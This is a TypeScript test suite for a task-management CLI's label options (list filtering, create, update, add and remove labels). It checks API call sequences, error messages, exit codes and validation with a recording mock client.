const LABEL_NEW = "0b0c4a5e-6f71-4a2b-8c3d-4e5f6a7b8c93";

function labelClient(calls: Call[], task: Record<string, unknown> = {}) {
  return recordingClient(calls, (call) => {
    if (call.path === "/v1/users/me/organizations")
      return { data: [{ id: "org-1", slug: "acme", role: "member" }] };
    if (call.path.startsWith("/v1/drive/labels") && call.method === "GET")
      return {
        data: [
          { id: LABEL_BACKEND, displayName: "Backend" },
          { id: LABEL_TRIAGE, displayName: "Triage" },
        ],
      };
    if (call.path === "/v1/drive/labels" && call.method === "POST")
      return { data: { id: LABEL_NEW, displayName: "New" } };
    if (call.method === "GET" && call.path === `/v1/tasks/${TASK_UUID}`)
      return { data: { id: TASK_UUID, ...task } };
    if (call.method === "GET") return { data: [] };
    return { data: { id: TASK_UUID, ...task } };
  });
}

test("tasks list --label filters by the tag id in the slug's organization", async () => {
  const calls: Call[] = [];
  await runTasksCommand({
    client: labelClient(calls),
    stdout: { write: () => undefined },
    json: true,
    options: { label: " backend ", "organization-slug": "acme" },
  });
  assert.equal(
    calls[1].path,
    "/v1/drive/labels?scope=org&organizationId=org-1&kind=TAG",
  );
  assert.ok(calls[2].path.includes(`workspaceTagId=${LABEL_BACKEND}`));
});

test("tasks list --label rejects an unknown name and creates nothing", async () => {
  const calls: Call[] = [];
  await assert.rejects(
    runTasksCommand({
      client: labelClient(calls),
      stdout: { write: () => undefined },
      options: { label: "nope" },
    }),
    (error: Error) => {
      assert.match(error.message, /No label named "nope"/);
      assert.equal(classifyError(error).exitCode, EXIT_CODES.NOT_FOUND);
      return true;
    },
  );
  assert.equal(calls[0].path, "/v1/drive/labels?scope=me&kind=TAG");
  assert.ok(!calls.some((call) => call.method === "POST"));
});

test("tasks list takes one --label", async () => {
  await assert.rejects(
    runTasksCommand({
      client: labelClient([]),
      stdout: { write: () => undefined },
      options: { label: ["Backend", "Triage"] },
    }),
    /one --label/,
  );
});

test("tasks create attaches labels after Core accepts the Task, in its Workspace", async () => {
  const calls: Call[] = [];
  await runTasksCommand({
    client: labelClient(calls, {
      workspace: { id: "ws-1", organizationId: "org-1" },
      workspaceTags: [{ id: LABEL_TRIAGE, displayName: "Triage" }],
    }),
    stdout: { write: () => undefined },
    json: true,
    subcommand: "create",
    options: { description: "Brief", label: ["Backend", "New"] },
  });
  const writes = calls
    .filter((call) => call.method !== "GET")
    .map((call) => `${call.method} ${call.path}`);
  assert.deepEqual(writes, [
    "POST /v1/tasks",
    "POST /v1/drive/labels",
    `PATCH /v1/tasks/${TASK_UUID}`,
  ]);
  assert.equal(asRecord(calls[0].body).workspaceTagIds, undefined);
  assert.deepEqual(
    calls.find(
      (call) => call.method === "POST" && call.path === "/v1/drive/labels",
    )?.body,
    { scope: "org", organizationId: "org-1", kind: "TAG", displayName: "New" },
  );
  assert.deepEqual(calls.find((call) => call.method === "PATCH")?.body, {
    workspaceTagIds: [LABEL_TRIAGE, LABEL_BACKEND, LABEL_NEW],
    expectedWorkspaceTagIds: [LABEL_TRIAGE],
  });
});

test("tasks create names the created Task when its labels cannot be attached", async () => {
  const client = recordingClient([], (call) => {
    if (call.method === "POST" && call.path === "/v1/tasks")
      return {
        data: {
          id: TASK_UUID,
          identifier: "SOK-7",
          workspace: { id: "ws-1", organizationId: null },
        },
      };
    if (call.path.startsWith("/v1/drive/labels"))
      throw Object.assign(new Error("Forbidden"), { status: 403 });
    return { data: [] };
  });
  await assert.rejects(
    runTasksCommand({
      client,
      stdout: { write: () => undefined },
      subcommand: "create",
      options: { description: "Brief", label: "Backend" },
    }),
    (error: Error) => {
      assert.match(
        error.message,
        /^Task SOK-7 was created, but its labels were not attached: Forbidden/,
      );
      assert.deepEqual(classifyError(error), {
        code: "PERMISSION_DENIED",
        status: 403,
        exitCode: 4,
      });
      return true;
    },
  );
});

test("tasks create keeps the organization and target when the label PATCH fails", async () => {
  for (const [target, flags] of [
    [{ preprod: true }, "--preprod"],
    [
      { "api-url": "https://core.example.test" },
      "--api-url 'https://core.example.test'",
    ],
  ] as const) {
    const client = recordingClient([], (call) => {
      if (call.method === "POST" && call.path === "/v1/tasks")
        return {
          data: {
            id: TASK_UUID,
            workspace: { id: "ws-1", organizationId: "org-1" },
          },
        };
      if (
        call.path === "/v1/drive/labels?scope=org&organizationId=org-1&kind=TAG"
      )
        return { data: [{ id: LABEL_BACKEND, displayName: "Backend" }] };
      assert.equal(call.method, "PATCH");
      assert.equal(call.path, `/v1/tasks/${TASK_UUID}`);
      throw Object.assign(new Error("Forbidden"), { status: 403 });
    });
    await assert.rejects(
      runTasksCommand({
        client,
        stdout: { write() {} },
        subcommand: "create",
        options: {
          ...target,
          "organization-slug": "acme",
          description: "Brief",
          label: "Backend",
        },
      }),
      (error: Error) => {
        assert.ok(
          error.message.includes(
            `sokosumi ${flags} tasks update ${TASK_UUID} --organization-slug acme --label 'Backend'`,
          ),
          error.message,
        );
        assert.deepEqual(classifyError(error), {
          code: "PERMISSION_DENIED",
          status: 403,
          exitCode: 4,
        });
        return true;
      },
    );
  }
});

test("tasks create refuses to silently skip labels when Core returns no Task ID", async () => {
  const calls: Call[] = [];
  await assert.rejects(
    runTasksCommand({
      client: recordingClient(calls),
      stdout: { write() {} },
      subcommand: "create",
      options: { description: "Brief", label: "Backend" },
    }),
    /no Task ID.*labels were not attached.*before retrying/,
  );
  assert.deepEqual(
    calls.map((call) => call.path),
    ["/v1/tasks"],
  );
});

test("tasks update adds and removes labels against the Task's current tags", async () => {
  const calls: Call[] = [];
  await runTasksCommand({
    client: labelClient(calls, {
      // A moved Task: billed to its old organization, now in org-1's Workspace.
      organizationId: "org-billing",
      workspace: { id: "ws-1", organizationId: "org-1" },
      workspaceTags: [
        { id: LABEL_TRIAGE, displayName: "Triage" },
        { id: "0b0c4a5e-6f71-4a2b-8c3d-4e5f6a7b8c99", displayName: "Jev" },
      ],
    }),
    stdout: { write: () => undefined },
    json: true,
    subcommand: "update",
    positionalId: TASK_UUID,
    options: { label: "backend", "remove-label": "TRIAGE" },
  });
  assert.equal(
    calls[1].path,
    "/v1/drive/labels?scope=org&organizationId=org-1&kind=TAG",
  );
  const patch = calls.find((call) => call.method === "PATCH");
  assert.deepEqual(patch?.body, {
    workspaceTagIds: ["0b0c4a5e-6f71-4a2b-8c3d-4e5f6a7b8c99", LABEL_BACKEND],
    expectedWorkspaceTagIds: [
      LABEL_TRIAGE,
      "0b0c4a5e-6f71-4a2b-8c3d-4e5f6a7b8c99",
    ],
  });
});

test("tasks update rejects a name in both --label and --remove-label", async () => {
  const calls: Call[] = [];
  await assert.rejects(
    runTasksCommand({
      client: labelClient(calls),
      stdout: { write: () => undefined },
      subcommand: "update",
      positionalId: TASK_UUID,
      options: { label: "Backend", "remove-label": "backend" },
    }),
    /both --label and --remove-label/,
  );
  assert.equal(calls.length, 0);
});

test("tasks get prints the Task's labels", async () => {
  const output: string[] = [];
  await runTasksCommand({
    client: labelClient([], {
      workspaceTags: [{ id: LABEL_BACKEND, displayName: "Backend" }],
    }),
    stdout: { write: (value) => output.push(value) },
    subcommand: "get",
    positionalId: TASK_UUID,
  });
  assert.match(output.join(""), /labels: Backend/);
});

test("--remove-label is refused outside tasks update", async () => {
  for (const subcommand of ["create", "list"]) {
    const calls: Call[] = [];
    await assert.rejects(
      runTasksCommand({
        client: labelClient(calls),
        stdout: { write: () => undefined },
        subcommand,
        options: { description: "Brief", "remove-label": "Backend" },
      }),
      /--remove-label works only with `tasks update`/,
    );
    assert.equal(calls.length, 0);
  }
});

test("tasks create creates no label when another check fails first", async () => {
  for (const options of [
    { status: "RUNNING" },
    { parent: "SOK4-404" },
    // A UUID is not looked up first; Core refuses the create itself.
    { parent: PEER_UUID },
  ]) {
    const calls: Call[] = [];
    const client = recordingClient(calls, (call) => {
      if (call.path === "/v1/tasks/SOK4-404")
        throw Object.assign(new Error("Task not found"), { status: 404 });
      if (call.method === "POST" && call.path === "/v1/tasks")
        throw Object.assign(new Error("Parent not found"), { status: 404 });
      return { data: [] };
    });
    await assert.rejects(
      runTasksCommand({
        client,
        stdout: { write: () => undefined },
        subcommand: "create",
        options: { description: "Brief", label: "New", ...options },
      }),
    );
    assert.ok(
      !calls.some((call) => call.path.startsWith("/v1/drive/labels")),
      JSON.stringify(options),
    );
  }
});

test("label flag misuse exits 2 before any request", async () => {
  const cases: [string, CommandOptions][] = [
    ["list", { label: ["A", "B"] }],
    ["create", { description: "Brief", "remove-label": "A" }],
    ["update", { label: "A", "remove-label": "a" }],
    ["update", { label: "  " }],
  ];
  for (const [subcommand, options] of cases) {
    const calls: Call[] = [];
    await assert.rejects(
      runTasksCommand({
        client: labelClient(calls),
        stdout: { write: () => undefined },
        subcommand,
        positionalId: TASK_UUID,
        options,
      }),
      (error: Error) => classifyError(error).exitCode === EXIT_CODES.VALIDATION,
    );
    assert.equal(calls.length, 0, `${subcommand} ${JSON.stringify(options)}`);
  }
});

test("a malformed label response is an error, not a tag id", async () => {
  const client = recordingClient([], (call) =>
    call.path.startsWith("/v1/drive/labels")
      ? { data: [{ id: 7, displayName: "Backend" }] }
      : { data: [] },
  );
  await assert.rejects(
    runTasksCommand({
      client,
      stdout: { write: () => undefined },
      options: { label: "Backend" },
    }),
    /Invalid label response/,
  );
});

test("a label vocabulary that is not a list is an error, not an empty one", async () => {
  const client = recordingClient([], (call) =>
    call.path.startsWith("/v1/drive/labels")
      ? { data: { labels: [] } }
      : { data: [] },
  );
  await assert.rejects(
    runTasksCommand({
      client,
      stdout: { write: () => undefined },
      options: { label: "Backend" },
    }),
    /Invalid label response: expected a list/,
  );
});
